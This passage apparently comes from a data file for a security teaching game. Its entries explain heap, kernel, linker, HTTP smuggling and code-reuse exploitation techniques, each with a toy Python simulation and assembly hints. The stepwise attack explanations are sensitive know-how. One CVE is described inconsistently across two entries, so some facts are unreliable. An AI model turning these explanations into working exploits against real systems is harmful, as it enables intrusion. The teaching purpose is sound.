        self.code = 0
        self.error = 0

    def init_verdict(self, code, error):
        self.code = code
        self.error = error
        return self.code + self.error

class NfHookSlow:
    def __init__(self):
        self.nf_drop = 0
        self.nf_accept = 1
        self.processed = 0
        self.uaf_data = 0

    def free_packet(self, pkt):
        pkt.refcount -= 1
        pkt.data = 0
        pkt.freed = 1
        return pkt.freed

    def process_packet(self, pkt):
        pkt.data += 1337
        self.processed += 1
        return pkt.data

    def hook_slow(self, verdict, pkt):
        if verdict.code == self.nf_drop:
            self.free_packet(pkt)
        if verdict.error >= self.nf_accept:
            self.process_packet(pkt)
        if pkt.freed == 1:
            self.uaf_data = pkt.data
        return self.uaf_data

verdict = Verdict()
verdict.init_verdict(0, 1)
pkt = Packet(48879, 10, 20)
hook = NfHookSlow()
result = hook.hook_slow(verdict, pkt)
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl', 'subl'],
      description: 'First cmpl checks verdict.code against NF_DROP (0) — it matches, triggering free_packet where subl decrements refcount and movl zeros the packet data (simulating kfree_skb); second cmpl checks verdict.error against NF_ACCEPT (1) — it also matches, so process_packet\'s addl adds 1337 to the already-zeroed freed memory, demonstrating the use-after-free window where the kernel processes a freed packet as if it were still live',
    },
  },
  {
    id: 'unsafe-unlink',
    name: 'UNSAFE UNLINK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted heap chunk forward/backward pointers grant an arbitrary write primitive during free-list consolidation.',
    explanation:
      'The unsafe unlink attack targets glibc\'s ptmalloc2 heap allocator, which manages free chunks in doubly-linked ' +
      'lists. When adjacent free chunks are consolidated during free(), the allocator unlinks a chunk by executing: ' +
      'FD = P->fd; BK = P->bk; FD->bk = BK; BK->fd = FD. If an attacker overflows from one heap chunk into the ' +
      'metadata of the next — corrupting its fd and bk pointers — the unlink operation writes an attacker-controlled ' +
      'value to an attacker-chosen address, yielding a write-what-where primitive. This technique was foundational to ' +
      'early heap exploitation (CVE-2001-0144 in OpenSSH, CVE-2003-0201 in Samba\'s call_trans2open). Modern glibc ' +
      'added safe unlinking checks (fd->bk == P && bk->fd == P), but the "unsafe unlink" variant bypasses them by ' +
      'setting fd and bk to point back into a known global pointer table (e.g., an array of chunk pointers at a fixed ' +
      'address), so the integrity check passes while still achieving a controlled relative overwrite. The attacker then ' +
      'leverages this to corrupt a GOT entry or __free_hook, redirecting execution to shellcode or a one-gadget. ' +
      'CVE-2024-2961 in glibc\'s iconv() demonstrated that even a 1–3 byte heap overflow can corrupt tcache fd pointers ' +
      'for a similar arbitrary-write chain leading to RCE. In the assembly, corrupt_metadata\'s movl overwrites the ' +
      'chunk\'s fd/bk fields with attacker-supplied values (GOT address and shellcode pointer); unsafe_unlink\'s movl ' +
      'then performs the unlink dereference — writing the corrupted bk value (0xDEADBEEF) into the GOT entry slot, ' +
      'the arbitrary write that redirects the next library call to attacker-controlled code.',
    code:
`# CVE pattern: heap unlink corruption — arbitrary write via fd/bk pointer overwrite
class FreeChunk:
    def __init__(self, idx, size):
        self.idx = idx
        self.size = size
        self.fd = 0
        self.bk = 0
        self.freed = 0

class HeapAllocator:
    def __init__(self):
        self.bins = 0
        self.got_entry = 12345
        self.write_target = 0

    def link_free(self, chunk, next_chunk):
        chunk.fd = next_chunk.idx
        next_chunk.bk = chunk.idx
        chunk.freed = 1
        return chunk.fd

    def unsafe_unlink(self, chunk):
        fd_val = chunk.fd
        bk_val = chunk.bk
        self.write_target = bk_val
        self.got_entry = fd_val
        return self.write_target

    def corrupt_metadata(self, chunk, fake_fd, fake_bk):
        chunk.fd = fake_fd
        chunk.bk = fake_bk
        return chunk.fd + chunk.bk

chunk_a = FreeChunk(1, 128)
chunk_b = FreeChunk(2, 128)
alloc = HeapAllocator()
alloc.link_free(chunk_a, chunk_b)
got_addr = 134520832
shellcode_addr = 3735928559
alloc.corrupt_metadata(chunk_b, got_addr, shellcode_addr)
result = alloc.unsafe_unlink(chunk_b)
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'corrupt_metadata\'s movl overwrites chunk fd/bk fields with attacker-controlled GOT address (134520832) and shellcode pointer (0xDEADBEEF); unsafe_unlink\'s movl then dereferences the corrupted pointers, writing the fake bk value into got_entry — the arbitrary write primitive that redirects the next library call to attacker shellcode',
    },
  },
  {
    id: 'dirty-pagetable',
    name: 'DIRTY PAGETABLE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Freed page reclaimed as a page table entry lets the attacker map arbitrary kernel physical memory into userspace with read/write, achieving full privilege escalation.',
    explanation:
      'Dirty Pagetable is a data-only exploitation technique that weaponizes double-free or use-after-free ' +
      'vulnerabilities in the Linux kernel by reclaiming a freed memory page as a page table entry (PTE) page. ' +
      'The attack proceeds in four stages: (1) trigger a double-free or UAF to return a victim page to the buddy ' +
      'allocator\'s free list; (2) drain the per-CPU page (PCP) allocator so the kernel pulls from the buddy free ' +
      'list when allocating page tables; (3) trigger a userspace mmap() or page fault that causes the kernel to ' +
      'allocate a new PTE page — which reuses the freed victim page; (4) write crafted PTE values through the ' +
      'dangling reference, mapping arbitrary physical addresses (including kernel text, credential structures, or ' +
      'DMA regions) into attacker-controlled userspace with read/write permissions. Because PTEs are pure data ' +
      'interpreted by the MMU hardware, this bypasses every software mitigation: KASLR, SMEP/SMAP, kCFI, shadow ' +
      'stacks, and W^X — the CPU\'s page walker simply follows the corrupted entries. The attacker then patches ' +
      'kernel text (e.g. overwriting setresuid() to skip permission checks) or directly modifies the current ' +
      'task\'s cred structure to set uid/gid to 0, achieving root. CVE-2024-0582 in io_uring\'s fixed buffer ' +
      'registration was exploited via Dirty Pagetable on kernels 5.14 through 6.6, and CVE-2024-50264 — which ' +
      'won the 2025 Pwnie Award for Best Privilege Escalation — combined this technique with BPF JIT spraying ' +
      'for a devastating exploit chain. In the assembly, free_page\'s movl zeros the refcount (simulating the ' +
      'buddy allocator return), but install_pte\'s movl reuses the same stack region as a PTE page; the final ' +
      'movl writes the kernel text physical address (0x1000000) into the PTE slot, and read_mapped\'s addl + ret ' +
      'returns the mapped value — the MMU is now serving kernel memory to userspace.',
    code:
`# CVE pattern: freed page reused as PTE — maps kernel memory to userspace
class PageFrame:
    def __init__(self, pfn, order):
        self.pfn = pfn
        self.order = order
        self.refcount = 1
        self.freed = 0

class BuddyAllocator:
    def __init__(self):
        self.free_head = 0
        self.alloc_count = 0

    def alloc_page(self):
        self.alloc_count += 1
        page = PageFrame(self.alloc_count, 0)
        return page

    def free_page(self, page):
        page.refcount -= 1
        page.freed = 1
        self.free_head = page.pfn
        return page.pfn

class PageTable:
    def __init__(self):
        self.pte_phys = 0
        self.present = 0
        self.rw = 0
        self.user = 0

    def install_pte(self, phys_addr, writable):
        self.pte_phys = phys_addr
        self.present = 1
        self.rw = writable
        self.user = 1
        return self.pte_phys

    def read_mapped(self):
        if self.present == 1:
            return self.pte_phys + self.rw
        return 0

alloc = BuddyAllocator()
victim_page = alloc.alloc_page()
alloc.free_page(victim_page)
pte = PageTable()
pte.install_pte(victim_page.pfn, 1)
kernel_text_phys = 16777216
pte.pte_phys = kernel_text_phys
pte.rw = 1
leaked = pte.read_mapped()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'free_page\'s movl zeros the refcount and marks the page freed, returning it to the buddy allocator; install_pte\'s movl reuses the same freed page as a PTE, setting present=1 and rw=1; the final movl overwrites pte_phys with 0x1000000 (kernel text physical address) — read_mapped\'s addl confirms the MMU now maps kernel memory to userspace with write permission',
    },
  },
  {
    id: 'house-of-force',
    name: 'HOUSE OF FORCE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Overwriting the wilderness (top) chunk size to -1 lets a crafted malloc wrap the heap pointer to any target address.',
    explanation:
      'House of Force targets glibc\'s wilderness (top) chunk — the large unsplit remainder at the end of ' +
      'the heap that services requests when no freed chunk fits. The attacker overflows into the top chunk\'s ' +
      'size field and sets it to -1 (0xFFFFFFFF on 32-bit, 0xFFFFFFFFFFFFFFFF on 64-bit), making the ' +
      'allocator believe it has nearly unlimited heap space. A subsequent malloc() with a calculated size ' +
      '(target_address - top_chunk_address - header_overhead) advances the internal top pointer past the ' +
      'target. The next normal-sized allocation returns a chunk overlapping the target — typically ' +
      '__malloc_hook, __free_hook, or a GOT entry — giving the attacker an arbitrary write primitive. ' +
      'Writing a one_gadget or system() address into __malloc_hook achieves code execution on the next ' +
      'malloc() call. The technique was introduced by Phantasmal Phantasmagoria in "The Malloc Maleficarum" ' +
      '(2005) and remained viable until glibc 2.29 added a top chunk size sanity check (size <= arena ' +
      'system_mem). It is still relevant for embedded systems and older distributions. ' +
      'In the assembly, overflow_top\'s `movl` writes -1 into the top_size stack slot via the `0 - 1` ' +
      'expression; force_malloc\'s `addl` advances top_base by the attacker-controlled distance, wrapping ' +
      'the pointer past the heap into the target region; overwrite_hook\'s `movl` then plants 0xDEADBEEF ' +
      '(a shellcode address) into the hook slot at the target, and the final `movl` into result confirms ' +
      'the write landed.',
    code:
`# CVE pattern: wilderness size → -1, crafted malloc wraps top to __malloc_hook
class Arena:
    def __init__(self):
        self.top_base = 134217728
        self.top_size = 131072
        self.alloc_count = 0
        self.hook_value = 0

    def overflow_top(self):
        self.top_size = 0 - 1
        return self.top_size

    def force_malloc(self, distance):
        self.top_base += distance
        self.top_size -= distance
        self.alloc_count += 1
        return self.top_base

    def overwrite_hook(self, addr):
        self.hook_value = addr
        return self.hook_value

arena = Arena()
arena.overflow_top()
target = 134520832
evil_distance = target - arena.top_base
arena.force_malloc(evil_distance)
hook_ptr = arena.force_malloc(32)
arena.overwrite_hook(3735928559)
result = arena.hook_value
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'subl'],
      description: 'overflow_top\'s movl writes -1 (0xFFFFFFFF) into the top_size stack slot, making the allocator believe it has unlimited heap; force_malloc\'s addl advances top_base by the attacker-controlled distance, wrapping past the heap boundary to the target address; overwrite_hook\'s movl plants 0xDEADBEEF (shellcode) at the overlapping allocation',
    },
  },
  {
    id: 'poison-null-byte',
    name: 'POISON NULL BYTE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A single null-byte overflow into an adjacent heap chunk\'s size field clears the PREV_INUSE flag, causing the allocator to merge chunks incorrectly and create overlapping allocations.',
    explanation:
      'The poison null byte exploits glibc malloc\'s chunk metadata layout: every heap chunk stores its ' +
      'size and a PREV_INUSE bit in the lowest bit of the size field. When a buffer overflow writes exactly ' +
      'one null byte (0x00) past its allocation boundary — typically from a missing string terminator or an ' +
      'off-by-one in length calculation — it zeroes the least significant byte of the next chunk\'s size ' +
      'field. This simultaneously shrinks the apparent chunk size and clears the PREV_INUSE flag. When that ' +
      'chunk is later freed, malloc\'s consolidation logic reads the prev_size field (normally ignored when ' +
      'PREV_INUSE is set) and merges backwards into what it believes is a free predecessor chunk. Because the ' +
      'size was corrupted, the merged free region extends past the original chunk boundaries and overlaps with ' +
      'a third chunk still in use. The next malloc() from this region returns a pointer that aliases the ' +
      'victim chunk, giving the attacker simultaneous read/write access — leaking heap pointers and libc ' +
      'addresses, or overwriting function pointers for code execution. ' +
      'The technique was documented by Google Project Zero in 2014 and remains viable across glibc versions; ' +
      'the how2heap project demonstrates it through glibc 2.35. CVE-2018-6789 (Exim mail server, CVSS 9.8) ' +
      'exploited a single-byte heap overflow in base64 decoding to achieve pre-authentication remote code ' +
      'execution on over 400,000 servers — the attacker corrupted an adjacent chunk\'s size to create ' +
      'overlapping allocations and hijack Exim\'s ACL control structures. The House of Einherjar variant ' +
      'extends this primitive by crafting a precise prev_size value to target a specific consolidation merge ' +
      'distance, and CVE-2023-6246 (glibc __fortify_fail heap overflow) demonstrated a similar single-byte ' +
      'corruption path to privilege escalation. ' +
      'In the assembly, write_data\'s `movl` stores attacker input into each chunk\'s data slot; the ' +
      'null-byte overflow appears as `movl` writing 512 into b\'s size (down from 528, modeling 0x210→0x200) ' +
      'and `movl` zeroing b\'s prev_inuse flag; consolidate_back\'s `addl` merges the corrupted chunk size ' +
      'into the predecessor\'s size field, extending the free region to overlap chunk C; the final `movl` ' +
      'plants 0xDEADBEEF into c\'s prev_size through the overlapping allocation, confirming attacker-' +
      'controlled access to adjacent heap memory.',
    code:
`# CVE pattern: null-byte off-by-one into next chunk size → overlapping alloc
class HeapChunk:
    def __init__(self, size, prev_inuse):
        self.size = size
        self.prev_inuse = prev_inuse
        self.prev_size = 0
        self.data = 0
        self.freed = 0

    def write_data(self, val):
        self.data = val
        return self.data

class MallocState:
    def __init__(self):
        self.free_count = 0
        self.overlap = 0

    def free_chunk(self, chunk):
        chunk.freed = 1
        self.free_count += 1
        return self.free_count

    def consolidate_back(self, freed, prev):
        prev.size += freed.size
        self.overlap = 1
        return prev.size

a = HeapChunk(256, 1)
b = HeapChunk(528, 1)
c = HeapChunk(256, 1)
a.write_data(1094795585)
b.write_data(1111638594)
c.write_data(3735928559)
b.size = 512
b.prev_inuse = 0
b.prev_size = 256
state = MallocState()
state.free_chunk(b)
state.consolidate_back(b, a)
c.data = 0
c.prev_size = 3735928559
leaked = c.prev_size
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'write_data\'s movl stores attacker input into each chunk\'s data slot; the null-byte overflow appears as movl writing 512 into b\'s size (corrupted from 528, modeling 0x210→0x200) and movl zeroing b\'s prev_inuse; consolidate_back\'s addl merges the corrupted size into the predecessor, extending the free region past chunk C\'s boundary; the final movl plants 0xDEADBEEF into c\'s prev_size through the overlap',
    },
  },
  {
    id: 'clfs-log-corruption',
    name: 'CLFS LOG FILE CORRUPTION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Crafted CLFS log file base-block metadata triggers a use-after-free in the Windows kernel driver, granting SYSTEM privileges to any local user.',
    explanation:
      'The Windows Common Log File System (CLFS) driver — clfs.sys — parses on-disk Base Log File (BLF) ' +
      'metadata structures in kernel mode. A crafted BLF file with corrupted container context or client ' +
      'context offsets tricks the driver into freeing a kernel object while retaining an internal pointer ' +
      'to it. When the freed memory is reclaimed via heap spraying (typically NtQuerySystemInformation ' +
      'pool spray), the dangling pointer dereferences attacker-controlled data, granting an arbitrary ' +
      'read/write primitive in kernel space. The attacker then walks the EPROCESS linked list to locate ' +
      'the SYSTEM token and copies it to their own process, achieving full privilege escalation. ' +
      'CLFS has been the single most exploited Windows kernel attack surface since 2022, with at least ' +
      'six zero-day exploits captured in the wild: CVE-2022-24521 (reported by NSA and CrowdStrike), ' +
      'CVE-2022-37969, CVE-2023-23376, CVE-2023-28252 (used by Nokoyawa ransomware to deploy payloads ' +
      'on Windows servers), CVE-2024-49138 (exploited in the wild before December 2024 patch), and ' +
      'CVE-2025-29824 (exploited against IT, financial, and retail targets in the US, Venezuela, Spain, ' +
      'and Saudi Arabia — Microsoft warned of widespread ransomware deployment). All share the same root ' +
      'cause: the CLFS driver trusts on-disk metadata offsets without sufficient bounds validation, and ' +
      'corrupted log files can be created by any unprivileged user via the CreateLogFile API. ' +
      'In the assembly, `movl` stores the original kernel object fields (handler, pool_tag) into stack ' +
      'slots during allocate; release_ctx zeroes them but the dangling pointer in ClfsContext persists — ' +
      '`movl` writes attacker-sprayed values (0xDEADBEEF) into the freed slots and `addl` in deref_stale ' +
      'reads through the same offsets, providing the kernel read/write primitive that enables token theft.',
    code:
`# CVE pattern: CLFS BLF metadata corruption — UAF to SYSTEM token theft
class KernelPool:
    def __init__(self, tag, size):
        self.tag = tag
        self.size = size
        self.handler = 0
        self.pool_tag = 0
        self.freed = 0

    def allocate(self, handler, pool_tag):
        self.handler = handler
        self.pool_tag = pool_tag
        return self.handler

    def release(self):
        self.handler = 0
        self.pool_tag = 0
        self.freed = 1
        return self.freed

class ClfsContext:
    def __init__(self, base_offset):
        self.base_offset = base_offset
        self.container_ctx = 0
        self.stale_ref = 0
        self.corrupted = 0

    def parse_blf(self, pool):
        self.container_ctx = pool.handler
        self.stale_ref = pool.pool_tag
        return self.container_ctx

    def deref_stale(self):
        result = self.container_ctx + self.stale_ref
        self.corrupted = 1
        return result

pool = KernelPool(1129270867, 192)
pool.allocate(4196352, 1129270867)
ctx = ClfsContext(4096)
ctx.parse_blf(pool)
pool.release()
pool.handler = 3735928559
pool.pool_tag = 4196608
leaked = ctx.deref_stale()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the kernel object handler and pool_tag into stack slots during allocate; release zeroes them but ClfsContext retains the stale reference — movl writes attacker-sprayed values (0xDEADBEEF) into the freed slots and addl in deref_stale reads through the same dangling offsets, providing the kernel read/write primitive used to steal the SYSTEM token from the EPROCESS list',
    },
  },
  {
    id: 'partial-overwrite',
    name: 'PARTIAL POINTER OVERWRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Single-byte overflow corrupts only the LSB of an adjacent pointer, redirecting it to a nearby attacker-controlled address while bypassing ASLR.',
    explanation:
      'Partial pointer overwrite (CWE-787 / CWE-122 adjacent) exploits x86 little-endian byte ordering to turn ' +
      'a minimal one-byte overflow into a full control-flow hijack without defeating ASLR. On a 64-bit system, ' +
      'ASLR randomizes the upper bytes of code and heap addresses, but the lower 12 bits (page offset) are always ' +
      'deterministic. A single-byte heap or stack overflow spills into the least significant byte of an adjacent ' +
      'pointer — changing only its low 8 bits (256 possible offsets) while leaving the ASLR-randomized upper bytes ' +
      'intact. The attacker heap-grooms a shellcode payload at a known offset within the same 256-byte window as the ' +
      'original target, so the one-byte corruption lands the redirected pointer squarely on their payload. ' +
      'CVE-2021-3156 (sudo Baron Samedit, CVSS 7.8) is the textbook real-world example: an off-by-one heap overflow ' +
      'in sudoedit\'s backslash-escape parsing corrupted the LSB of an adjacent service_user struct pointer. Qualys ' +
      'demonstrated that this single-byte corruption was sufficient to redirect sudo\'s nss_load_library() to an ' +
      'attacker-controlled shared object, achieving root on Ubuntu, Debian, Fedora, and every major Linux distribution ' +
      'without brute-forcing ASLR. The vulnerability existed since July 2011 (sudo 1.8.2). CVE-2018-16865 (systemd-journald, ' +
      'CVSS 7.8) used an alloca-based stack overflow that partially overwrote a return-address byte, redirecting execution ' +
      'within the same code page — Qualys achieved a local root shell in 10 minutes on i386. CVE-2023-6246 (glibc ' +
      '__vsyslog_internal) was also noted as exploitable via partial heap pointer overwrite. ' +
      'In the assembly, movl stores the original fd_ptr into a stack slot; addl in overflow_lsb adds the attacker\'s ' +
      'byte offset (128) to the base pointer, redirecting it within the same page — the upper ASLR-randomized bytes ' +
      'from bk_ptr survive untouched. imull in follow_fd then multiplies the corrupted pointer value as an operand, ' +
      'effectively dereferencing the redirected address into the attacker\'s nearby payload.',
    code:
`# CVE pattern: 1-byte heap overflow corrupts pointer LSB — ASLR bypass
class HeapChunk:
    def __init__(self, size, fd_ptr):
        self.size = size
        self.fd_ptr = fd_ptr
        self.bk_ptr = fd_ptr
        self.written = 0

    def overflow_lsb(self, new_lsb):
        self.fd_ptr = self.bk_ptr + new_lsb
        self.written = 1
        return self.fd_ptr

    def follow_fd(self):
        result = self.fd_ptr * 2
        return result

class Payload:
    def __init__(self, base, shellcode):
        self.base = base
        self.shellcode = shellcode
        self.executed = 0

    def trigger(self, redirected):
        result = redirected + self.shellcode
        self.executed = 1
        return result

chunk = HeapChunk(64, 4196352)
payload = Payload(4196480, 3735928559)
chunk.overflow_lsb(128)
target = chunk.follow_fd()
hijacked = payload.trigger(target)
print(hijacked)
`,
    badAsm: {
      patterns: ['addl', 'imull'],
      description: 'addl in overflow_lsb adds the attacker\'s byte (128) to the base pointer stored in bk_ptr, corrupting only the LSB of fd_ptr while the upper ASLR-randomized bytes survive — imull in follow_fd multiplies the corrupted pointer as an operand, dereferencing the redirected address into attacker-controlled memory at +128 offset without requiring any ASLR information leak',
    },
  },
  {
    id: 'ret2dlresolve',
    name: 'RET2DLRESOLVE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Attacker forges fake ELF relocation, symbol, and string table entries to trick the dynamic linker into resolving an arbitrary function — bypassing ASLR without any memory leak.',
    explanation:
      'ret2dlresolve abuses the ELF lazy binding mechanism to resolve attacker-chosen functions (e.g. system()) ' +
      'without knowing libc\'s base address, completely bypassing ASLR. On Linux, the dynamic linker defers symbol ' +
      'resolution until a function is first called — the PLT stub pushes a relocation index onto the stack and ' +
      'jumps to _dl_runtime_resolve. The resolver walks three ELF sections: .rel.plt (Elf64_Rela) to find the ' +
      'relocation entry, .dynsym (Elf64_Sym) to find the symbol, and .dynstr to read the function name string. ' +
      'The attacker overwrites the stack to return into the PLT stub with a crafted relocation index that points ' +
      'past the real .rel.plt into attacker-controlled memory. There, fake Elf64_Rela, Elf64_Sym, and string ' +
      'table entries are staged so that the .dynstr lookup yields "system" instead of the original function name. ' +
      'The resolver dutifully resolves system(), writes its address into the GOT slot, and jumps to it with ' +
      'attacker-supplied arguments (e.g. "/bin/sh"). The technique was first described in Nergal\'s 2001 Phrack ' +
      'paper "Advanced return-into-lib(c)" and is now automated by pwntools\' Ret2dlresolvePayload. It only works ' +
      'under No RELRO or Partial RELRO — Full RELRO marks the GOT read-only at startup. Related dynamic-linker ' +
      'CVEs include CVE-2023-4911 (Looney Tunables — ld.so buffer overflow in GLIBC_TUNABLES parsing, CVSS 7.8) ' +
      'and CVE-2025-4802 (dlopen LD_LIBRARY_PATH bypass in static setuid binaries). ' +
      'In the assembly, the fake relocation index is loaded via movl and added to the section base; the resolver\'s ' +
      'addl computes the symbol name pointer from dynstr_base + name_off, and a second movl writes the resolved ' +
      'address into the GOT slot — from that point every subsequent PLT call jumps to the attacker\'s chosen function.',
    code:
`# CVE pattern: ret2dlresolve — forge ELF entries to hijack lazy binding
class FakeReloc:
    def __init__(self, got_off, sym_idx):
        self.got_off = got_off
        self.sym_idx = sym_idx
        self.r_type = 7
        self.resolved = 0

class FakeSym:
    def __init__(self, name_off):
        self.name_off = name_off
        self.value = 0
        self.bound = 0

def plt_stub(reloc_idx):
    result = reloc_idx + 0
    return result

def dl_fixup(reloc, sym, dynstr_base):
    name_addr = dynstr_base + sym.name_off
    sym.value = name_addr
    sym.bound = 1
    reloc.resolved = sym.value
    return reloc.resolved

plt_base = 4198448
got_slot = 6295552
dynstr = 4196352

fake_r = FakeReloc(got_slot, 42)
fake_s = FakeSym(128)

idx = plt_stub(fake_r.sym_idx)
resolved = dl_fixup(fake_r, fake_s, dynstr)
got_val = fake_r.got_off + resolved
print(got_val)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads the crafted relocation index (sym_idx 42) from the stack — this index points past the real .rel.plt into attacker-controlled memory containing a fake Elf64_Rela and Elf64_Sym chain; addl in dl_fixup computes the name pointer (dynstr_base + name_off) which resolves to "system" instead of the original function, and a final movl writes the resolved libc address into the GOT slot so all subsequent PLT calls jump to the attacker\'s chosen function',
    },
  },
  {
    id: 'http-request-smuggling',
    name: 'HTTP REQUEST SMUGGLING',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'Conflicting Content-Length and Transfer-Encoding headers cause front-end and back-end servers to disagree on request boundaries, letting an attacker inject a hidden second request.',
    explanation:
      'HTTP request smuggling (CWE-444) exploits ambiguity in how layered HTTP processors — reverse proxies, ' +
      'load balancers, and origin servers — determine where one request ends and the next begins. The HTTP/1.1 ' +
      'spec provides two framing mechanisms: Content-Length (CL) specifies the body size in bytes, and ' +
      'Transfer-Encoding: chunked (TE) uses size-prefixed chunks terminated by a zero-length chunk. When a ' +
      'message contains both headers, compliant servers must prefer TE — but many implementations disagree, ' +
      'creating a desync. In a CL.TE attack, the front-end proxy uses Content-Length and forwards the full ' +
      'body, but the back-end uses Transfer-Encoding and stops reading at the first zero chunk, treating the ' +
      'remaining bytes as the start of a NEW request. This smuggled request bypasses all front-end security — ' +
      'WAF rules, authentication checks, and access controls — because the proxy never sees it as a separate ' +
      'request. CVE-2023-25690 (Apache httpd mod_proxy, CVSS 9.8) allowed request smuggling via crafted ' +
      'request URIs sent through mod_rewrite and mod_proxy, enabling full request and response manipulation. ' +
      'CVE-2024-1135 (Gunicorn, CVSS 7.5) failed to validate conflicting Transfer-Encoding headers, allowing ' +
      'request desynchronization, cache poisoning, and session hijacking. CVE-2024-34350 (Next.js, CVSS 7.5) ' +
      'caused response queue poisoning through inconsistent HTTP request interpretation when rewrites were ' +
      'enabled. ' +
      'In the assembly, the two parsers produce different boundary values via independent movl instructions — ' +
      'cmpl then compares these endpoints, and the subl in the smuggle-length calculation reveals the exact ' +
      'number of bytes that slip past the front-end\'s view into the back-end\'s request queue.',
    code:
`# CVE pattern: HTTP request smuggling — CL.TE desync hides a second request
class HttpMessage:
    def __init__(self, cl_hdr, te_chunk, total):
        self.cl_hdr = cl_hdr
        self.te_chunk = te_chunk
        self.total = total
        self.smuggled = 0

class ProxyParser:
    def __init__(self):
        self.boundary = 0
        self.forwarded = 0

    def parse_cl(self, msg):
        self.boundary = msg.cl_hdr
        self.forwarded = self.boundary
        return self.forwarded

class OriginParser:
    def __init__(self):
        self.boundary = 0
        self.consumed = 0

    def parse_te(self, msg):
        self.boundary = msg.te_chunk
        self.consumed = self.boundary
        return self.consumed

msg = HttpMessage(128, 64, 200)
proxy = ProxyParser()
origin = OriginParser()

front_end = proxy.parse_cl(msg)
back_end = origin.parse_te(msg)

if front_end > back_end:
    msg.smuggled = front_end - back_end

print(msg.smuggled)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'subl'],
      description: 'movl loads the Content-Length boundary (128) into the proxy parser and the Transfer-Encoding chunk size (64) into the origin parser — these independent stores produce the desync; cmpl compares the two endpoints, confirming the proxy forwarded more bytes than the origin consumed; subl computes the smuggled byte count (128 - 64 = 64), representing the hidden second request that bypasses all front-end security controls',
    },
  },
  {
    id: 'jop-chain',
    name: 'JUMP-ORIENTED PROGRAMMING',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Chains indirect-jump gadgets through a dispatcher loop to execute arbitrary code without using return instructions, bypassing shadow-stack and return-address signing defenses.',
    explanation:
      'Jump-Oriented Programming (JOP) is a code-reuse attack that chains short instruction sequences (gadgets) ' +
      'ending in indirect jumps (jmp *%rax, jmp *(%rbx)) instead of the RET instructions used by ROP. A central ' +
      '"dispatcher" gadget acts as a trampoline: it loads the next gadget address from an attacker-controlled ' +
      'dispatch table, jumps to it, and each functional gadget jumps back to the dispatcher after performing ' +
      'its operation. Because no RET instruction is ever executed, JOP completely defeats return-address ' +
      'protections including Intel CET shadow stacks, ARM Pointer Authentication (PAC) on LR, and compiler-based ' +
      'Return Address Protection (RAP). The technique was formalized by Bletsch et al. (ASIACCS 2011), who proved ' +
      'Turing-complete computation using only indirect jumps on x86. In practice, JOP-style forward-edge gadget ' +
      'chains have become essential on platforms where hardware return-address signing blocks traditional ROP: ' +
      'Operation Triangulation (Kaspersky, 2023), a zero-click iOS exploit chain leveraging CVE-2023-32434 ' +
      '(XNU kernel integer overflow), required PAC-aware code-reuse techniques on Apple A-series chips because ' +
      'hardware return-address signing rendered classic ROP infeasible. Modern mitigations like Intel CET Indirect ' +
      'Branch Tracking (IBT) and ARM Branch Target Identification (BTI) attempt to limit JOP by requiring ' +
      'ENDBR64/BTI landing-pad instructions at valid jump targets, but incomplete compiler coverage and gadgets ' +
      'that naturally start with these bytes keep JOP viable on all major architectures. ' +
      'In the assembly, the dispatch loop generates movl (loading the next gadget index from the table), addl ' +
      '(advancing the payload accumulator), and jmp (indirect transfer to the selected gadget) — the complete ' +
      'absence of call/ret pairs is the hallmark distinguishing JOP from traditional ROP.',
    code:
`# CVE pattern: JOP — dispatcher chains jump gadgets without return instructions
class DispatchTable:
    def __init__(self, size):
        self.size = size
        self.index = 0
        self.target = 0
        self.payload = 0

class Gadget:
    def __init__(self, addr, effect):
        self.addr = addr
        self.effect = effect
        self.executed = 0

    def run(self, table):
        self.executed = 1
        table.payload = table.payload + self.effect
        table.index = table.index + 1
        return table.index

table = DispatchTable(4)
g0 = Gadget(4096, 10)
g1 = Gadget(4128, 20)
g2 = Gadget(4160, 30)
g3 = Gadget(4192, 40)

while table.index < table.size:
    target = table.index
    if target == 0:
        table.index = g0.run(table)
    elif target == 1:
        table.index = g1.run(table)
    elif target == 2:
        table.index = g2.run(table)
    else:
        table.index = g3.run(table)

print(table.payload)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'jmp'],
      description: 'movl loads the next gadget index from the dispatch table into a register — this is the dispatcher reading the attacker-controlled jump target; addl advances the payload accumulator inside each gadget, simulating the side-effect of each functional gadget in the chain; jmp performs the indirect control-flow transfer to the selected gadget without touching the return stack — the complete absence of call/ret pairs is the hallmark of JOP and the reason shadow-stack defenses like Intel CET cannot detect the hijacked control flow',
    },
  },
  {
    id: 'cachewarp-invd',
    name: 'CACHEWARP FAULT INJECTION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Malicious hypervisor selectively drops dirty cache lines via INVD, reverting security-critical stores and bypassing authentication in encrypted VMs.',
    explanation:
      'CacheWarp (CVE-2023-20592) is a software-based fault injection attack against AMD SEV-ES and SEV-SNP ' +
      'encrypted virtual machines, presented at USENIX Security 2024 by researchers from CISPA Helmholtz Center ' +
      'and Graz University of Technology. The malicious hypervisor issues the x86 INVD instruction to invalidate ' +
      'a CPU cache line without writing it back to memory — silently dropping the VM\'s most recent store to that ' +
      'address on single-store granularity. When the VM reads the variable again, it sees the old (stale) value ' +
      'instead of the value it just wrote. Two primitives enable the attack: "timewarp" resets the return address ' +
      'to re-execute prior code, and "dropforge" reverts a security-critical write to its pre-store value. ' +
      'Researchers demonstrated three attacks: bypassing OpenSSH authentication by dropping the "auth failed" ' +
      'return-value store so the caller sees a stale "success" value; escalating to root by reverting a sudo ' +
